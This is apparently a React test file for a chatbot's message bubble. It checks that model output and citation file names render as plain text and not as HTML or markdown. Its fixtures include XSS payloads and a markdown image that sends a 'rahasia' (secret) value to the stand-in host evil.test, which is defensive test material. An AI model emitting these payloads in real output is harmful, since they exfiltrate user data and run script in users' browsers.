// A chat bubble. Model output is untrusted text: it must never become HTML, a link, or an image request.
import { cleanup, render } from "@testing-library/react";
import { afterEach, expect, it } from "vite-plus/test";
import { Message } from "./message";

afterEach(cleanup);

const HOSTILE =
  '<img src=x onerror="alert(1)"> ![a](http://evil.test/?d=rahasia) [klik](http://evil.test) ' +
  '<a href="http://evil.test">klik</a> <script>alert(1)</script> <iframe src="http://evil.test"></iframe>';

it("shows model output as plain text, never as HTML or markdown", () => {
  const { container } = render(<Message role="assistant" content={HOSTILE} citations={[]} />);
  expect(container.querySelector("img, a, script, iframe")).toBeNull();
  expect(container.textContent).toContain(HOSTILE);
});

it("shows which documents the answer came from", () => {
  const { container } = render(
    <Message
      role="assistant"
      content="Refund diproses 7 hari kerja."
      citations={[
        { source_id: "s1", name: "Kebijakan-Refund.pdf", page: 3 },
        { source_id: "s2", name: "FAQ.docx", page: null },
      ]}
    />,
  );
  expect(container.textContent).toContain("Kebijakan-Refund.pdf · hal. 3");
  expect(container.textContent).toContain("FAQ.docx");
  expect(container.textContent).not.toContain("null");
});

it("a hostile file name in a citation is also plain text", () => {
  const { container } = render(
    <Message
      role="assistant"
      content="Ok"
      citations={[{ source_id: "s1", name: "<img src=x onerror=alert(1)>.pdf", page: 1 }]}
    />,
  );
  expect(container.querySelector("img")).toBeNull();
  expect(container.textContent).toContain("<img src=x onerror=alert(1)>.pdf");
});

it("marks whose message it is", () => {
  const user = render(<Message role="user" content="Halo" citations={[]} />);
  expect((user.container.firstElementChild as HTMLElement).dataset.role).toBe("user");
  cleanup();
  const bot = render(<Message role="assistant" content="Halo juga" citations={[]} />);
  expect((bot.container.firstElementChild as HTMLElement).dataset.role).toBe("assistant");
});
